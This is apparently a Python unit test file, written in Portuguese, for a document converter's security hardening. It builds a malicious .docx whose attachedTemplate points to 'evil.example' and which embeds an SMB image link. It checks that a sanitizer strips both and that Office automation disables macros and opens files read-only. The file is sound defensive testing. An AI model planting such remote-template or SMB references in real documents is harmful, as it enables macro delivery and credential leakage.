"""
SEC-01 — Automação do Office com macros desligadas e documentos sanitizados.

O Office não roda no CI: o objeto COM é simulado e registramos a ordem das operações.
"""
import os
import sys
import tempfile
import unittest
import zipfile
from unittest import mock

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from core import converter  # noqa: E402
from core.ooxml_sanitizer import sanitizar_ooxml  # noqa: E402

TMP = tempfile.mkdtemp(prefix="prisma_sec01_")


class _Gravador:
    """Imita um objeto COM: grava atribuições e chamadas na lista compartilhada."""

    def __init__(self, log, nome):
        object.__setattr__(self, "_log", log)
        object.__setattr__(self, "_nome", nome)

    def __setattr__(self, k, v):
        self._log.append(("set", f"{self._nome}.{k}", v))

    def __getattr__(self, k):
        filho = _Gravador(self._log, f"{self._nome}.{k}")
        return filho

    def __call__(self, *a, **kw):
        self._log.append(("call", self._nome, a, kw))
        if self._nome.endswith(("SaveAs", "ExportAsFixedFormat")):
            destino = a[1] if self._nome.endswith("ExportAsFixedFormat") else a[0]
            open(destino, "wb").write(b"%PDF-1.4 fake")
        return _Gravador(self._log, self._nome + "()")

    def __iter__(self):
        return iter([])


def _docx_com_template_remoto(caminho):
    rels_doc = (b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/settings" Target="settings.xml"/>'
                b'<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://exemplo.com/" TargetMode="External"/>'
                b'<Relationship Id="rId8" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="\\\\10.0.0.5\\x.png" TargetMode="External"/>'
                b'</Relationships>')
    rels_settings = (b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                     b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                     b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                     b'Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>')
    settings = (b'<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
                b'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
                b'<w:attachedTemplate r:id="rId1"/><w:zoom w:percent="100"/></w:settings>')
    with zipfile.ZipFile(caminho, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/document.xml", "<w:document/>")
        z.writestr("word/_rels/document.xml.rels", rels_doc)
        z.writestr("word/settings.xml", settings)
        z.writestr("word/_rels/settings.xml.rels", rels_settings)


class TestSanitizador(unittest.TestCase):
    def test_remove_template_e_imagem_remotos_mantendo_hyperlink(self):
        orig = os.path.join(TMP, "malicioso.docx")
        _docx_com_template_remoto(orig)
        limpo = sanitizar_ooxml(orig, tempfile.mkdtemp(dir=TMP))
        self.assertNotEqual(limpo, orig)
        with zipfile.ZipFile(limpo) as z:
            rs = z.read("word/_rels/settings.xml.rels").decode()
            rd = z.read("word/_rels/document.xml.rels").decode()
            st = z.read("word/settings.xml").decode()
            self.assertEqual(z.read("word/document.xml"), b"<w:document/>")
        self.assertNotIn("evil.example", rs)
        self.assertNotIn("attachedTemplate", st)
        self.assertIn("w:zoom", st)
        self.assertIn("https://exemplo.com/", rd)       # hyperlink fica
        self.assertNotIn("10.0.0.5", rd)                 # imagem remota (SMB) sai
        self.assertIn("settings.xml", rd)
        # o original não é alterado
        with zipfile.ZipFile(orig) as z:
            self.assertIn(b"evil.example", z.read("word/_rels/settings.xml.rels"))

    def test_arquivo_que_nao_e_ooxml_passa_direto(self):
        p = os.path.join(TMP, "x.ppt")
        open(p, "wb").write(b"\xd0\xcf\x11\xe0 binario")
        self.assertEqual(sanitizar_ooxml(p), p)


@mock.patch.object(converter, "SOFFICE", None)
class TestOfficeSeguro(unittest.TestCase):
    def _rodar(self, app_office, funcao, ext):
        log = []
        fake_win32 = mock.MagicMock()
        fake_win32.client.DispatchEx.side_effect = lambda progid: _Gravador(log, progid)
        fake_win32.client.Dispatch.side_effect = AssertionError("use DispatchEx")
        entrada = os.path.join(TMP, f"doc.{ext}")
        if ext == "docx":
            _docx_com_template_remoto(entrada)
        else:
            open(entrada, "wb").write(b"x")
        saida = os.path.join(TMP, f"saida_{ext}.pdf")
        with mock.patch.object(converter, "win32com", fake_win32, create=True), \
             mock.patch.object(converter, "pythoncom", mock.MagicMock(), create=True), \
             mock.patch.dict(converter.OFFICE, {app_office: True}):
            funcao(entrada, saida)
        return log, entrada

    def _verificar(self, log, nome_open):
        i_seg = next(i for i, e in enumerate(log) if e[0] == "set" and e[1].endswith(".AutomationSecurity"))
        self.assertEqual(log[i_seg][2], 3)
        i_open = next(i for i, e in enumerate(log) if e[0] == "call" and e[1].endswith(nome_open))
        self.assertLess(i_seg, i_open, "AutomationSecurity precisa vir antes do Open")
        self.assertTrue(log[i_open][3].get("ReadOnly"), "Open precisa ser somente leitura")
        return log[i_open]

    def test_word(self):
        log, entrada = self._rodar("word", converter.docx_para_pdf, "docx")
        abertura = self._verificar(log, "Documents.Open")
        self.assertNotEqual(os.path.abspath(entrada), abertura[2][0], "Word deve abrir a cópia sanitizada")
        self.assertIn(("set", "Word.Application.DisplayAlerts", 0), log)

    def test_excel(self):
        log, _ = self._rodar("excel", converter.xlsx_para_pdf, "xlsx")
        abertura = self._verificar(log, "Workbooks.Open")
        self.assertEqual(abertura[3].get("UpdateLinks"), 0)
        self.assertIn(("set", "Excel.Application.EnableEvents", False), log)

    def test_powerpoint(self):
        log, _ = self._rodar("powerpoint", converter.ppt_para_pdf, "ppt")
        self._verificar(log, "Presentations.Open")


if __name__ == "__main__":
    unittest.main()
